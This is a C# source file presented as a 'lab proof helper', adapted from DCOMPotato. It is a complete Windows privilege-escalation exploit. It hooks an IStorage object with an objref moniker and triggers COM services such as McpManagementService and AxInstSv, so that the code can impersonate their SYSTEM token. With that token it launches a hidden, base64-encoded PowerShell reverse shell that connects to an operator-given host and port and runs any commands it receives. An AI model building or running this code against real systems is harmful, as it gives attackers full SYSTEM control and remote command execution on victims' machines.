// Source-derived lab proof helper.
// Technique references:
//   - zcgonvh/DCOMPotato (McpManagementPotato.cs, GPL-3.0)
//   - "Objref-in-Stat: exploiting COM services in svchost for SeImpersonatePrivilege escalation -> SYSTEM" (2026-10)
// This reduced implementation adds the objref-moniker Stat hook and launches a bounded reverse shell.
using System;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using System.Threading;

namespace LabProof
{
    [StructLayout(LayoutKind.Sequential)]
    internal struct MULTI_QI
    {
        public IntPtr pIID;
        public IntPtr pItf;
        public int hr;
    }

    [StructLayout(LayoutKind.Sequential)]
    public class STATSTG
    {
        [MarshalAs(UnmanagedType.LPWStr)] public string pwcsName;
        public int type;
        [MarshalAs(UnmanagedType.I8)] public long cbSize;
        [MarshalAs(UnmanagedType.I8)] public long mtime;
        [MarshalAs(UnmanagedType.I8)] public long ctime;
        [MarshalAs(UnmanagedType.I8)] public long atime;
        [MarshalAs(UnmanagedType.I4)] public int grfMode;
        [MarshalAs(UnmanagedType.I4)] public int grfLocksSupported;
        public int clsid_data1;
        [MarshalAs(UnmanagedType.I2)] public short clsid_data2;
        [MarshalAs(UnmanagedType.I2)] public short clsid_data3;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b0;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b1;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b2;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b3;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b4;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b5;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b6;
        [MarshalAs(UnmanagedType.U1)] public byte clsid_b7;
        [MarshalAs(UnmanagedType.I4)] public int grfStateBits;
        [MarshalAs(UnmanagedType.I4)] public int reserved;
    }

    [StructLayout(LayoutKind.Sequential)]
    public class FILETIME
    {
        public int dwLowDateTime;
        public int dwHighDateTime;
    }

    [ComImport, InterfaceType(ComInterfaceType.InterfaceIsIUnknown), Guid("0000000A-0000-0000-C000-000000000046")]
    public interface ILockBytes
    {
        void ReadAt([In, MarshalAs(UnmanagedType.U8)] long ulOffset, [Out] IntPtr pv, [In, MarshalAs(UnmanagedType.U4)] int cb, [Out, MarshalAs(UnmanagedType.LPArray)] int[] pcbRead);
        void WriteAt([In, MarshalAs(UnmanagedType.U8)] long ulOffset, IntPtr pv, [In, MarshalAs(UnmanagedType.U4)] int cb, [Out, MarshalAs(UnmanagedType.LPArray)] int[] pcbWritten);
        void Flush();
        void SetSize([In, MarshalAs(UnmanagedType.U8)] long cb);
        void LockRegion([In, MarshalAs(UnmanagedType.U8)] long libOffset, [In, MarshalAs(UnmanagedType.U8)] long cb, [In, MarshalAs(UnmanagedType.U4)] int dwLockType);
        void UnlockRegion([In, MarshalAs(UnmanagedType.U8)] long libOffset, [In, MarshalAs(UnmanagedType.U8)] long cb, [In, MarshalAs(UnmanagedType.U4)] int dwLockType);
        void Stat([Out] STATSTG pstatstg, [In, MarshalAs(UnmanagedType.U4)] int grfStatFlag);
    }

    [ComImport, Guid("0000000B-0000-0000-C000-000000000046"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface IStorage
    {
        [return: MarshalAs(UnmanagedType.Interface)] System.Runtime.InteropServices.ComTypes.IStream CreateStream([In, MarshalAs(UnmanagedType.BStr)] string pwcsName, [In, MarshalAs(UnmanagedType.U4)] int grfMode, [In, MarshalAs(UnmanagedType.U4)] int reserved1, [In, MarshalAs(UnmanagedType.U4)] int reserved2);
        [return: MarshalAs(UnmanagedType.Interface)] System.Runtime.InteropServices.ComTypes.IStream OpenStream([In, MarshalAs(UnmanagedType.BStr)] string pwcsName, IntPtr reserved1, [In, MarshalAs(UnmanagedType.U4)] int grfMode, [In, MarshalAs(UnmanagedType.U4)] int reserved2);
        [return: MarshalAs(UnmanagedType.Interface)] IStorage CreateStorage([In, MarshalAs(UnmanagedType.BStr)] string pwcsName, [In, MarshalAs(UnmanagedType.U4)] int grfMode, [In, MarshalAs(UnmanagedType.U4)] int reserved1, [In, MarshalAs(UnmanagedType.U4)] int reserved2);
        [return: MarshalAs(UnmanagedType.Interface)] IStorage OpenStorage([In, MarshalAs(UnmanagedType.BStr)] string pwcsName, IntPtr pstgPriority, [In, MarshalAs(UnmanagedType.U4)] int grfMode, IntPtr snbExclude, [In, MarshalAs(UnmanagedType.U4)] int reserved);
        void CopyTo(int ciidExclude, [In, MarshalAs(UnmanagedType.LPArray)] Guid[] pIIDExclude, IntPtr snbExclude, [In, MarshalAs(UnmanagedType.Interface)] IStorage stgDest);
        void MoveElementTo([In, MarshalAs(UnmanagedType.BStr)] string pwcsName, [In, MarshalAs(UnmanagedType.Interface)] IStorage stgDest, [In, MarshalAs(UnmanagedType.BStr)] string pwcsNewName, [In, MarshalAs(UnmanagedType.U4)] int grfFlags);
        void Commit(int grfCommitFlags);
        void Revert();
        void EnumElements([In, MarshalAs(UnmanagedType.U4)] int reserved1, IntPtr reserved2, [In, MarshalAs(UnmanagedType.U4)] int reserved3, [MarshalAs(UnmanagedType.Interface)] out object ppVal);
        void DestroyElement([In, MarshalAs(UnmanagedType.BStr)] string pwcsName);
        void RenameElement([In, MarshalAs(UnmanagedType.BStr)] string pwcsOldName, [In, MarshalAs(UnmanagedType.BStr)] string pwcsNewName);
        void SetElementTimes([In, MarshalAs(UnmanagedType.BStr)] string pwcsName, [In] FILETIME pctime, [In] FILETIME patime, [In] FILETIME pmtime);
        void SetClass([In] ref Guid clsid);
        void SetStateBits(int grfStateBits, int grfMask);
        void Stat([Out] STATSTG pStatStg, int grfStatFlag);
    }

    internal static class Native
    {
        [DllImport("ole32.dll")] public static extern int CoInitializeEx(IntPtr reserved, uint coinit);
        [DllImport("ole32.dll")] public static extern void CoUninitialize();
        [DllImport("ole32.dll")] public static extern int CoInitializeSecurity(IntPtr secDesc, int authSvcCount, IntPtr authSvc, IntPtr reserved1, uint authnLevel, uint impLevel, IntPtr authList, uint capabilities, IntPtr reserved3);
        [DllImport("ole32.dll")] public static extern int CoCreateInstance(ref Guid clsid, IntPtr outer, uint clsctx, ref Guid iid, out IntPtr ppv);
        [DllImport("ole32.dll")] public static extern int CoGetInstanceFromIStorage(IntPtr serverInfo, ref Guid clsid, IntPtr outer, uint clsctx, IntPtr storage, uint count, [In, Out] MULTI_QI[] results);
        [DllImport("ole32.dll")] public static extern int CoImpersonateClient();
        [DllImport("ole32.dll")] public static extern int CoRevertToSelf();
        [DllImport("ole32.dll")] public static extern int CreateObjrefMoniker(IntPtr unknown, out IntPtr moniker);
        [DllImport("ole32.dll")] public static extern int CreateBindCtx(uint reserved, out IntPtr bindCtx);
        [DllImport("ole32.dll")] public static extern void CoTaskMemFree(IntPtr memory);
        [DllImport("ole32.dll")] public static extern int CoWaitForMultipleHandles(uint flags, uint timeout, uint count, [In] IntPtr[] handles, out uint index);
        [DllImport("ole32.dll")] public static extern int CoMarshalInterThreadInterfaceInStream(ref Guid riid, IntPtr unknown, out IntPtr stream);
        [DllImport("ole32.dll")] public static extern int CoGetInterfaceAndReleaseStream(IntPtr stream, ref Guid riid, out IntPtr ppv);
        [DllImport("ole32.dll", PreserveSig = false)] public static extern ILockBytes CreateILockBytesOnHGlobal(IntPtr global, bool deleteOnRelease);
        [DllImport("ole32.dll", PreserveSig = false)] public static extern IStorage StgCreateDocfileOnILockBytes(ILockBytes lockBytes, int mode, int reserved);

        [DllImport("advapi32.dll", SetLastError = true)] public static extern bool OpenProcessToken(IntPtr process, uint access, out IntPtr token);
        [DllImport("advapi32.dll", SetLastError = true)] public static extern bool OpenThreadToken(IntPtr thread, uint access, bool openAsSelf, out IntPtr token);
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)] public static extern bool LookupPrivilegeValue(string system, string name, out LUID luid);
        [DllImport("advapi32.dll", SetLastError = true)] public static extern bool AdjustTokenPrivileges(IntPtr token, bool disableAll, ref TOKEN_PRIVILEGES state, int length, IntPtr previous, IntPtr returnLength);
        [DllImport("advapi32.dll", SetLastError = true)] public static extern bool DuplicateTokenEx(IntPtr token, uint access, IntPtr attributes, int impLevel, int tokenType, out IntPtr primary);
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)] public static extern bool CreateProcessWithTokenW(IntPtr token, uint logonFlags, string application, StringBuilder commandLine, uint creationFlags, IntPtr environment, string currentDirectory, ref STARTUPINFO startup, out PROCESS_INFORMATION process);
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)] public static extern bool CreateProcessAsUserW(IntPtr token, string application, StringBuilder commandLine, IntPtr processAttributes, IntPtr threadAttributes, bool inheritHandles, uint creationFlags, IntPtr environment, string currentDirectory, ref STARTUPINFO startup, out PROCESS_INFORMATION process);

        [DllImport("kernel32.dll")] public static extern IntPtr GetCurrentThread();
        [DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();
        [DllImport("kernel32.dll", SetLastError = true)] public static extern bool CloseHandle(IntPtr handle);
        [DllImport("kernel32.dll", EntryPoint = "LocalFree", SetLastError = true)] public static extern IntPtr LocalFree(IntPtr memory);

        [StructLayout(LayoutKind.Sequential)] public struct LUID { public uint low; public int high; }
        [StructLayout(LayoutKind.Sequential)] public struct LUID_AND_ATTRIBUTES { public LUID luid; public uint attributes; }
        [StructLayout(LayoutKind.Sequential)] public struct TOKEN_PRIVILEGES { public uint count; public LUID_AND_ATTRIBUTES privilege; }
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        public struct STARTUPINFO
        {
            public int cb; public string reserved; public string desktop; public string title;
            public int x, y, xSize, ySize, xCountChars, yCountChars, fillAttribute;
            public int flags; public short showWindow; public short reserved2;
            public IntPtr reservedPtr, stdin, stdout, stderr;
        }
        [StructLayout(LayoutKind.Sequential)] public struct PROCESS_INFORMATION { public IntPtr process; public IntPtr thread; public int processId; public int threadId; }
        [StructLayout(LayoutKind.Sequential)] public struct SOLE_AUTHENTICATION_SERVICE { public uint authnSvc; public uint authzSvc; public IntPtr principalName; }
    }

    [ComVisible(true), ClassInterface(ClassInterfaceType.None)]
    internal sealed class StorageWrapper : IStorage
    {
        private readonly IStorage real;
        public static string Objref;
        private static readonly ManualResetEvent capturedEvent = new ManualResetEvent(false);
        private static int captureState;
        private static int captureCalls;
        private static readonly object captureLogLock = new object();
        private static readonly System.Collections.Generic.HashSet<string> loggedTags = new System.Collections.Generic.HashSet<string>();
        private static IntPtr systemPrimaryToken = IntPtr.Zero;

        public StorageWrapper(IStorage realStorage) { real = realStorage; }
        public static ManualResetEvent CapturedEvent { get { return capturedEvent; } }
        public static bool Captured { get { return Interlocked.CompareExchange(ref captureState, 0, 0) == 2; } }
        public static IntPtr SystemToken { get { return systemPrimaryToken; } }

        private static void CaptureLog(string tag, string detail)
        {
            bool show = false;
            lock (captureLogLock)
            {
                if (!loggedTags.Contains(tag)) { loggedTags.Add(tag); show = true; }
                if (captureCalls <= 12) show = true;
            }
            if (show) Program.Log("[diag] capture tag=" + tag + " call=" + captureCalls + " " + detail);
        }

        public static void Capture(string tag)
        {
            int call = Interlocked.Increment(ref captureCalls);
            if (Interlocked.CompareExchange(ref captureState, 1, 0) != 0)
            {
                if (call <= 12) Program.Log("[diag] capture tag=" + tag + " call=" + call + " skipped");
                return;
            }
            bool impersonating = false;
            try
            {
                int hr = Native.CoImpersonateClient();
                CaptureLog(tag, "CoImpersonateClient=0x" + hr.ToString("x8"));
                if (hr != 0) return;
                impersonating = true;
                IntPtr threadToken;
                if (!Native.OpenThreadToken(Native.GetCurrentThread(), 0x000F01FF, false, out threadToken))
                {
                    CaptureLog(tag, "OpenThreadToken err=" + Marshal.GetLastWin32Error());
                    return;
                }
                IntPtr primary = IntPtr.Zero;
                try
                {
                    bool isSystem = false;
                    string identityName = "unknown";
                    using (WindowsIdentity identity = new WindowsIdentity(threadToken))
                    {
                        isSystem = identity.IsSystem;
                        identityName = identity.Name;
                    }
                    CaptureLog(tag, "identity=" + identityName + " isSystem=" + isSystem);
                    if (!isSystem) return;
                    if (!Native.DuplicateTokenEx(threadToken, 0x000F01FF, IntPtr.Zero, 2, 1, out primary))
                    {
                        Program.Log("[-] DuplicateTokenEx failed: " + Marshal.GetLastWin32Error());
                        return;
                    }
                    systemPrimaryToken = primary;
                    Interlocked.Exchange(ref captureState, 2);
                    capturedEvent.Set();
                    if (impersonating) { Native.CoRevertToSelf(); impersonating = false; }
                    Program.Log("[+] SYSTEM primary token captured via " + tag);
                    if (Program.LaunchSystemProcess(primary))
                    {
                        Program.Log("[+] callback complete; exiting helper");
                        Environment.Exit(0);
                    }
                    return;
                }
                finally
                {
                    Native.CloseHandle(threadToken);
                }
            }
            finally
            {
                if (impersonating) Native.CoRevertToSelf();
                if (Interlocked.CompareExchange(ref captureState, 0, 1) == 1) Interlocked.Exchange(ref captureState, 0);
            }
        }

        public System.Runtime.InteropServices.ComTypes.IStream CreateStream(string pwcsName, int grfMode, int reserved1, int reserved2) { Capture("CreateStream"); return real.CreateStream(pwcsName, grfMode, reserved1, reserved2); }
        public System.Runtime.InteropServices.ComTypes.IStream OpenStream(string pwcsName, IntPtr reserved1, int grfMode, int reserved2) { Capture("OpenStream"); return real.OpenStream(pwcsName, reserved1, grfMode, reserved2); }
        public IStorage CreateStorage(string pwcsName, int grfMode, int reserved1, int reserved2) { Capture("CreateStorage"); return real.CreateStorage(pwcsName, grfMode, reserved1, reserved2); }
        public IStorage OpenStorage(string pwcsName, IntPtr pstgPriority, int grfMode, IntPtr snbExclude, int reserved) { Capture("OpenStorage"); return real.OpenStorage(pwcsName, pstgPriority, grfMode, snbExclude, reserved); }
        public void CopyTo(int ciidExclude, Guid[] pIIDExclude, IntPtr snbExclude, IStorage stgDest) { Capture("CopyTo"); real.CopyTo(ciidExclude, pIIDExclude, snbExclude, stgDest); }
        public void MoveElementTo(string pwcsName, IStorage stgDest, string pwcsNewName, int grfFlags) { Capture("MoveElementTo"); real.MoveElementTo(pwcsName, stgDest, pwcsNewName, grfFlags); }
        public void Commit(int grfCommitFlags) { Capture("Commit"); real.Commit(grfCommitFlags); }
        public void Revert() { Capture("Revert"); real.Revert(); }
        public void EnumElements(int reserved1, IntPtr reserved2, int reserved3, out object ppVal) { Capture("EnumElements"); real.EnumElements(reserved1, reserved2, reserved3, out ppVal); }
        public void DestroyElement(string pwcsName) { Capture("DestroyElement"); real.DestroyElement(pwcsName); }
        public void RenameElement(string pwcsOldName, string pwcsNewName) { Capture("RenameElement"); real.RenameElement(pwcsOldName, pwcsNewName); }
        public void SetElementTimes(string pwcsName, FILETIME pctime, FILETIME patime, FILETIME pmtime) { Capture("SetElementTimes"); real.SetElementTimes(pwcsName, pctime, patime, pmtime); }
        public void SetClass(ref Guid clsid) { Capture("SetClass"); real.SetClass(ref clsid); }
        public void SetStateBits(int grfStateBits, int grfMask) { Capture("SetStateBits"); real.SetStateBits(grfStateBits, grfMask); }
        public void Stat(STATSTG pStatStg, int grfStatFlag)
        {
            Capture("Stat");
            if (Captured) { real.Stat(pStatStg, grfStatFlag); return; }
            pStatStg.pwcsName = Objref;
            pStatStg.type = 1;
            pStatStg.cbSize = 0;
        }
    }

    internal static class Program
    {
        private static readonly Guid IID_IUnknown = new Guid("00000000-0000-0000-C000-000000000046");
        private static readonly Guid IID_IStorage = typeof(IStorage).GUID;
        internal static volatile string ReverseCommand;
        private static readonly object LogLock = new object();
        private static int launchState;
        private static IntPtr crossThreadStream;
        private static IntPtr demandStartRef;
        private static readonly ManualResetEvent workerDone = new ManualResetEvent(false);
        private static StorageWrapper wrapperKeepAlive;
        private static readonly Guid CLSID_Mcp = new Guid("A9819296-E5B3-4E67-8226-5E72CE9E1FB7");
        private static readonly Guid CLSID_AxInst = new Guid("90F18417-F0F1-484E-9D3C-59DCEEE5DBD8");

        [UnmanagedFunctionPointer(CallingConvention.Winapi)] private delegate int QueryInterfaceFn(IntPtr self, IntPtr riid, out IntPtr ppv);
        [UnmanagedFunctionPointer(CallingConvention.Winapi)] private delegate int RefFn(IntPtr self);
        [UnmanagedFunctionPointer(CallingConvention.Winapi)] private delegate int GetDisplayNameFn(IntPtr self, IntPtr bindCtx, IntPtr monikerLeft, out IntPtr displayName);

        private static QueryInterfaceFn hookQI;
        private static RefFn hookAddRef, hookRelease;

        private static int QueryHook(IntPtr self, IntPtr riid, out IntPtr ppv)
        {
            StorageWrapper.Capture("QI");
            ppv = IntPtr.Zero;
            if (riid == IntPtr.Zero) return unchecked((int)0x80004005);
            Guid g = (Guid)Marshal.PtrToStructure(riid, typeof(Guid));
            if (g == IID_IUnknown || g == IID_IStorage)
            {
                ppv = self;
                return 0;
            }
            return unchecked((int)0x80004002);
        }
        private static int AddRefHook(IntPtr self)
        {
            StorageWrapper.Capture("AddRef");
            return 1;
        }
        private static int ReleaseHook(IntPtr self)
        {
            StorageWrapper.Capture("Release");
            return 1;
        }

        private static void InstallUnknownHooks(IntPtr interfacePtr)
        {
            IntPtr vtbl = Marshal.ReadIntPtr(interfacePtr);
            hookQI = new QueryInterfaceFn(QueryHook);
            hookAddRef = new RefFn(AddRefHook);
            hookRelease = new RefFn(ReleaseHook);
            Marshal.WriteIntPtr(vtbl, 0, Marshal.GetFunctionPointerForDelegate(hookQI));
            Marshal.WriteIntPtr(vtbl, IntPtr.Size, Marshal.GetFunctionPointerForDelegate(hookAddRef));
            Marshal.WriteIntPtr(vtbl, IntPtr.Size * 2, Marshal.GetFunctionPointerForDelegate(hookRelease));
        }

        internal static void Log(string line)
        {
            lock (LogLock)
            {
                Console.WriteLine(line);
                Console.Out.Flush();
            }
        }

        internal static bool LaunchSystemProcess(IntPtr token)
        {
            if (Interlocked.CompareExchange(ref launchState, 1, 0) != 0) return false;
            try
            {
                Native.PROCESS_INFORMATION pi;
                Native.STARTUPINFO si = new Native.STARTUPINFO();
                si.cb = Marshal.SizeOf(typeof(Native.STARTUPINFO));
                si.desktop = "WinSta0\\Default";
                bool launched = Native.CreateProcessAsUserW(token, null, new StringBuilder(ReverseCommand), IntPtr.Zero, IntPtr.Zero, false, 0x08000000, IntPtr.Zero, null, ref si, out pi);
                int err = Marshal.GetLastWin32Error();
                Log("[diag] CreateProcessAsUserW=" + launched + " err=" + err);
                if (!launched && (err == 87 || err == 6 || err == 2))
                {
                    pi = new Native.PROCESS_INFORMATION();
                    si = new Native.STARTUPINFO();
                    si.cb = Marshal.SizeOf(typeof(Native.STARTUPINFO));
                    launched = Native.CreateProcessAsUserW(token, null, new StringBuilder(ReverseCommand), IntPtr.Zero, IntPtr.Zero, false, 0, IntPtr.Zero, null, ref si, out pi);
                    err = Marshal.GetLastWin32Error();
                    Log("[diag] CreateProcessAsUserW(flags=0)=" + launched + " err=" + err);
                }
                if (!launched)
                {
                    pi = new Native.PROCESS_INFORMATION();
                    si = new Native.STARTUPINFO();
                    si.cb = Marshal.SizeOf(typeof(Native.STARTUPINFO));
                    si.desktop = "WinSta0\\Default";
                    launched = Native.CreateProcessWithTokenW(token, 2, null, new StringBuilder(ReverseCommand), 0, IntPtr.Zero, null, ref si, out pi);
                    err = Marshal.GetLastWin32Error();
                    Log("[diag] CreateProcessWithTokenW(logon=2,flags=0)=" + launched + " err=" + err);
                }
                if (!launched)
                {
                    Log("[-] all process creation methods failed");
                    Interlocked.Exchange(ref launchState, 0);
                    return false;
                }
                Log("[+] SYSTEM reverse shell launched pid=" + pi.processId);
                Native.CloseHandle(pi.thread);
                Native.CloseHandle(pi.process);
                return true;
            }
            catch (Exception ex)
            {
                Log("[-] process launch exception: " + ex.GetType().Name + ": " + ex.Message);
                Interlocked.Exchange(ref launchState, 0);
                return false;
            }
        }

        private static string MakeObjref(IntPtr wrapperPtr)
        {
            IntPtr moniker, bindCtx, namePtr;
            int hr = Native.CreateObjrefMoniker(wrapperPtr, out moniker);
            if (hr != 0) throw new COMException("CreateObjrefMoniker", hr);
            hr = Native.CreateBindCtx(0, out bindCtx);
            if (hr != 0) throw new COMException("CreateBindCtx", hr);
            IntPtr vtbl = Marshal.ReadIntPtr(moniker);
            IntPtr fn = Marshal.ReadIntPtr(vtbl, IntPtr.Size * 20);
            GetDisplayNameFn getDisplayName = Marshal.GetDelegateForFunctionPointer<GetDisplayNameFn>(fn);
            hr = getDisplayName(moniker, bindCtx, IntPtr.Zero, out namePtr);
            if (hr != 0) throw new COMException("IMoniker.GetDisplayName", hr);
            string value = Marshal.PtrToStringUni(namePtr);
            Native.CoTaskMemFree(namePtr);
            return value;
        }

        private static void EnablePrivilege(string name)
        {
            IntPtr token;
            Native.OpenProcessToken(Native.GetCurrentProcess(), 0x28, out token);
            try
            {
                Native.LUID luid;
                if (!Native.LookupPrivilegeValue(null, name, out luid)) return;
                Native.TOKEN_PRIVILEGES tp = new Native.TOKEN_PRIVILEGES();
                tp.count = 1; tp.privilege.luid = luid; tp.privilege.attributes = 2;
                bool ok = Native.AdjustTokenPrivileges(token, false, ref tp, Marshal.SizeOf(tp), IntPtr.Zero, IntPtr.Zero);
                int err = Marshal.GetLastWin32Error();
                Console.WriteLine("[diag] enable " + name + "=" + ok + " err=" + err);
            }
            finally { Native.CloseHandle(token); }
        }

        private static string BuildReverseShellCommand(string host, int port, string nonce)
        {
            string ps = "$ErrorActionPreference='SilentlyContinue';" +
                "$c=New-Object System.Net.Sockets.TcpClient('" + host + "'," + port + ");" +
                "$s=$c.GetStream();$r=New-Object System.IO.StreamReader($s);$w=New-Object System.IO.StreamWriter($s);$w.AutoFlush=$true;" +
                "$w.WriteLine('RAVEN_SYSTEM_REVERSE_SHELL_" + nonce + "');" +
                "$w.WriteLine('RAVEN_SHELL_READY>');" +
                "while(($l=$r.ReadLine()) -ne $null){if($l -eq 'exit'){break};" +
                "$o=(Invoke-Expression $l 2>&1 | Out-String);$w.WriteLine($o);$w.WriteLine('RAVEN_SHELL_PROMPT>')};$c.Close()";
            string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes(ps));
            return "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand " + encoded;
        }

        private static void DemandStart(Guid clsid)
        {
            IntPtr started;
            Guid iid = IID_IUnknown;
            int hr = Native.CoCreateInstance(ref clsid, IntPtr.Zero, 4, ref iid, out started);
            Program.Log("[diag] demandStart " + clsid + " hr=0x" + hr.ToString("x8"));
            if (hr == 0) demandStartRef = started;
        }

        private static int TriggerOnly(Guid clsid, IntPtr storageProxy)
        {
            IntPtr iidPtr = Marshal.AllocHGlobal(16);
            Marshal.Copy(IID_IUnknown.ToByteArray(), 0, iidPtr, 16);
            MULTI_QI[] qis = new MULTI_QI[1];
            qis[0].pIID = iidPtr;
            Guid local = clsid;
            Program.Log("[diag] trigger " + clsid + " calling");
            int hr = Native.CoGetInstanceFromIStorage(IntPtr.Zero, ref local, IntPtr.Zero, 4, storageProxy, 1, qis);
            Program.Log("[diag] trigger " + clsid + " hr=0x" + hr.ToString("x8"));
            Marshal.FreeHGlobal(iidPtr);
            return hr;
        }

        private static void WorkerMain()
        {
            int co = Native.CoInitializeEx(IntPtr.Zero, 0);
            Program.Log("[diag] worker CoInitializeEx=" + co);
            Guid iid = typeof(IStorage).GUID;
            IntPtr proxy;
            int hr = Native.CoGetInterfaceAndReleaseStream(crossThreadStream, ref iid, out proxy);
            Program.Log("[diag] cross-apartment unmarshal hr=0x" + hr.ToString("x8") + " proxy=" + proxy.ToInt64().ToString("x"));
            if (hr == 0 && proxy != IntPtr.Zero)
            {
                TriggerOnly(CLSID_Mcp, proxy);
                if (!StorageWrapper.Captured)
                {
                    Thread.Sleep(800);
                    Program.Log("[diag] first vector did not capture; trying AxInstSv");
                    TriggerOnly(CLSID_AxInst, proxy);
                }
            }
            workerDone.Set();
            Native.CoUninitialize();
        }

        private static void PumpForCallbacks()
        {
            IntPtr[] handles = new IntPtr[] {
                StorageWrapper.CapturedEvent.SafeWaitHandle.DangerousGetHandle(),
                workerDone.SafeWaitHandle.DangerousGetHandle()
            };
            while (!StorageWrapper.Captured && !workerDone.WaitOne(0))
            {
                uint idx;
                Native.CoWaitForMultipleHandles(0x18, 500, 2, handles, out idx);
            }
            Program.Log("[diag] callback pump ended captured=" + StorageWrapper.Captured + " workerDone=" + workerDone.WaitOne(0));
        }

        [STAThread]
        private static int Main(string[] args)
        {
            if (args.Length != 4 || args[0] != "--reverse")
            {
                Console.Error.WriteLine("usage: ObjrefSystemHelper --reverse HOST PORT NONCE");
                return 2;
            }
            int port;
            if (!int.TryParse(args[2], out port) || port < 1 || port > 65535 || args[3].Length < 8 || args[3].Length > 64)
            {
                Console.Error.WriteLine("[-] invalid reverse shell arguments");
                return 2;
            }
            string commandLine = BuildReverseShellCommand(args[1], port, args[3]);
            Program.ReverseCommand = commandLine;
            EnablePrivilege("SeImpersonatePrivilege");
            EnablePrivilege("SeAssignPrimaryTokenPrivilege");
            EnablePrivilege("SeIncreaseQuotaPrivilege");

            int coHr = Native.CoInitializeEx(IntPtr.Zero, 2);
            Console.WriteLine("[diag] CoInitializeEx=" + coHr);
            IntPtr authPtr = Marshal.AllocHGlobal(Marshal.SizeOf(typeof(Native.SOLE_AUTHENTICATION_SERVICE)));
            Native.SOLE_AUTHENTICATION_SERVICE auth = new Native.SOLE_AUTHENTICATION_SERVICE { authnSvc = 10, authzSvc = 0, principalName = IntPtr.Zero };
            Marshal.StructureToPtr(auth, authPtr, false);
            int secHr = Native.CoInitializeSecurity(IntPtr.Zero, 1, authPtr, IntPtr.Zero, 2, 3, IntPtr.Zero, 0x40, IntPtr.Zero);
            Marshal.FreeHGlobal(authPtr);
            Console.WriteLine("[diag] CoInitializeSecurity=0x" + secHr.ToString("x8"));
            Thread watchdog = new Thread(delegate() {
                Thread.Sleep(15000);
                Program.Log("[-] watchdog timeout waiting for COM callback");
                Environment.Exit(23);
            });
            watchdog.IsBackground = true;
            watchdog.Start();

            IStorage real = null;
            StorageWrapper wrapper = null;
            IntPtr wrapperPtr = IntPtr.Zero;
            try
            {
                ILockBytes lockBytes = Native.CreateILockBytesOnHGlobal(IntPtr.Zero, true);
                real = Native.StgCreateDocfileOnILockBytes(lockBytes, 0x1012, 0);
                wrapper = new StorageWrapper(real);
                GC.KeepAlive(wrapper);
                wrapperPtr = Marshal.GetComInterfaceForObject(wrapper, typeof(IStorage));
                string objref = MakeObjref(wrapperPtr);
                StorageWrapper.Objref = objref;
                Console.WriteLine("[diag] objref length=" + objref.Length + " prefix=" + objref.StartsWith("objref:"));
            }
            catch (Exception ex)
            {
                Console.Error.WriteLine("[-] setup failed: " + ex);
                return 20;
            }

            wrapperKeepAlive = wrapper;
            DemandStart(CLSID_Mcp);
            Guid iidStorage = typeof(IStorage).GUID;
            Program.Log("[diag] cross-apartment marshal calling");
            int marshalHr = Native.CoMarshalInterThreadInterfaceInStream(ref iidStorage, wrapperPtr, out crossThreadStream);
            Program.Log("[diag] cross-apartment marshal hr=0x" + marshalHr.ToString("x8") + " stream=" + crossThreadStream.ToInt64().ToString("x"));
            if (marshalHr != 0 || crossThreadStream == IntPtr.Zero)
            {
                Console.Error.WriteLine("[-] could not marshal IStorage to trigger apartment");
                return 24;
            }
            InstallUnknownHooks(wrapperPtr);
            Thread worker = new Thread(WorkerMain);
            worker.IsBackground = true;
            worker.Start();
            PumpForCallbacks();
            if (!StorageWrapper.Captured || StorageWrapper.SystemToken == IntPtr.Zero)
            {
                Console.Error.WriteLine("[-] no usable SYSTEM impersonation token captured");
                return 21;
            }
            Program.Log("[+] SYSTEM token captured; waiting for callback launch");
            Thread.Sleep(1000);
            return 0;
        }
    }
}
